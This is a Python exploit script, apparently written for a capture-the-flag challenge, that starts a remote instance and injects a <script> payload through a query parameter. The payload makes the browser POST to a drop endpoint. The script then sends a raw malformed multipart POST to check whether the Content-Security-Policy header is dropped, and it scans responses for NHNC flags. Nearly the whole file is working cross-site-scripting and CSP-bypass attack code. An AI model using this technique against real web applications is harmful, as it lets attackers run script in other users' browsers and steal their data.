#!/usr/bin/env python3
from __future__ import annotations

import base64
import importlib.util
import json
import re
import socket
import ssl
import struct
import time
import urllib.parse
from pathlib import Path


ROOT = Path(__file__).resolve().parent
JSON_OUT = ROOT / "105_remote_malformed_post_view_oracle.json"
TEXT_OUT = ROOT / "105_remote_malformed_post_view_oracle.out"
MARKER = "COD105_REMOTE_MALFORMED_POST_VIEW"


def load(name: str, file: str):
    spec = importlib.util.spec_from_file_location(name, ROOT / file)
    if spec is None or spec.loader is None:
        raise RuntimeError(f"cannot load {file}")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


remote17 = load("remote17_for_105", "17_remote_instance_surface_probe.py")
remote85 = load("remote85_for_105", "85_remote_midspan_header_oracle.py")


def raw_http(url_base: str, raw_path: str, timeout: int = 15, limit: int = 1_000_000) -> dict:
    u = urllib.parse.urlparse(url_base)
    host = u.hostname or ""
    port = u.port or (443 if u.scheme == "https" else 80)
    host_header = host if u.port in (None, 80, 443) else f"{host}:{port}"
    req = (
        f"POST {raw_path} HTTP/1.1\r\n"
        f"Host: {host_header}\r\n"
        "User-Agent: codex105-remote-malformed-post\r\n"
        "Content-Type: multipart/form-data\r\n"
        "Content-Length: 0\r\n"
        "Connection: close\r\n\r\n"
    ).encode("latin1")
    sock = socket.create_connection((host, port), timeout=timeout)
    try:
        if u.scheme == "https":
            ctx = ssl.create_default_context()
            sock = ctx.wrap_socket(sock, server_hostname=host)
        sock.settimeout(timeout)
        sock.sendall(req)
        chunks = []
        total = 0
        while total < limit:
            try:
                chunk = sock.recv(min(65536, limit - total))
            except socket.timeout:
                break
            if not chunk:
                break
            chunks.append(chunk)
            total += len(chunk)
    finally:
        try:
            sock.close()
        except Exception:
            pass
    data = b"".join(chunks)
    head, _, body = data.partition(b"\r\n\r\n")
    first = head.split(b"\r\n", 1)[0].decode("latin1", "replace")
    status = None
    m = re.match(r"HTTP/\S+\s+(\d+)", first)
    if m:
        status = int(m.group(1))
    headers = {}
    for line in head.split(b"\r\n")[1:]:
        if b":" in line:
            k, v = line.split(b":", 1)
            headers[k.decode("latin1", "replace").lower()] = v.strip().decode("latin1", "replace")
    text = body.decode("utf-8", "replace")
    return {
        "status": status,
        "reason": first,
        "headers": headers,
        "body_len": len(body),
        "body_prefix": text[:800],
        "body_prefix_b64": base64.b64encode(body[:900]).decode(),
        "has_warning": "<b>Warning</b>" in text or "Warning:" in text,
        "has_marker": MARKER in text,
        "has_script": "<script>" in text.lower(),
        "has_flag": "NHNC{" in text,
    }


def normal_http(url: str) -> dict:
    status, headers, body = remote17.http(url)
    text = body.decode("utf-8", "replace")
    return {
        "status": status,
        "headers": {k.lower(): v for k, v in headers.items()},
        "body_len": len(body),
        "has_marker": MARKER in text,
        "has_script": "<script>" in text.lower(),
        "has_flag": "NHNC{" in text,
        "body_prefix": text[:500],
    }


def main() -> int:
    report: dict = {"approach": "remote parity for malformed-POST CSP suppression on active view.php"}
    rc = 0
    start_report: dict = {}
    try:
        start_report, web_url = remote85.start_remote_instance()
        report["start"] = start_report
        report["web_url"] = web_url
        if not web_url:
            rc = 1
            return rc

        script = (
            "<script>"
            "fetch('/drop.php?slot=codex105',{method:'POST',body:'" + MARKER + "'})"
            "</script>"
        )
        name = b"''''" + struct.pack("<H", 0x1800)
        loc = remote17.create_note(web_url, name, b"", "codex105")
        report["note_location"] = loc
        if not loc:
            rc = 1
            return rc

        parsed = urllib.parse.urlparse(loc)
        path = parsed.path + ("?" + parsed.query if parsed.query else "")
        path = path + "&" + urllib.parse.urlencode({"carry": script})
        full_url = urllib.parse.urljoin(web_url.rstrip("/") + "/", path.lstrip("/"))
        report["active_path"] = path
        report["normal_get"] = normal_http(full_url)
        time.sleep(0.2)
        report["malformed_post"] = raw_http(web_url, path)
        csp = report["malformed_post"].get("headers", {}).get("content-security-policy", "")
        report["summary"] = {
            "normal_get_csp": bool(report["normal_get"].get("headers", {}).get("content-security-policy", "")),
            "malformed_post_csp": bool(csp),
            "malformed_post_active_body": (
                not csp
                and report["malformed_post"].get("has_marker")
                and report["malformed_post"].get("has_script")
            ),
            "flags": [
                flag
                for row in (report["normal_get"], report["malformed_post"])
                for flag in re.findall(r"NHNC\{[^}\r\n]{1,200}\}", row.get("body_prefix", ""))
            ],
        }
    except Exception as exc:
        report["exception"] = {"type": type(exc).__name__, "message": str(exc)}
        rc = 1
    finally:
        try:
            if start_report:
                remote85.delete_remote_instance(start_report)
        except Exception as exc:
            report["delete_exception"] = {"type": type(exc).__name__, "message": str(exc)}
        report["delete"] = start_report.get("delete_response") if start_report else None
        JSON_OUT.write_text(json.dumps(report, indent=2, sort_keys=True), encoding="utf-8")
        lines = [
            "# remote malformed POST view oracle",
            f"web_url={report.get('web_url')}",
            f"active_path={report.get('active_path')}",
            f"summary={json.dumps(report.get('summary'), sort_keys=True)}",
            f"normal_get_status={report.get('normal_get', {}).get('status')} normal_get_csp={'content-security-policy' in report.get('normal_get', {}).get('headers', {})}",
            f"malformed_status={report.get('malformed_post', {}).get('status')} malformed_csp={'content-security-policy' in report.get('malformed_post', {}).get('headers', {})} warning={report.get('malformed_post', {}).get('has_warning')} script={report.get('malformed_post', {}).get('has_script')} marker={report.get('malformed_post', {}).get('has_marker')}",
            f"exception={report.get('exception')} delete={report.get('delete')}",
        ]
        TEXT_OUT.write_text("\n".join(lines) + "\n", encoding="utf-8")
        print(TEXT_OUT.read_text())
    return rc


if __name__ == "__main__":
    raise SystemExit(main())
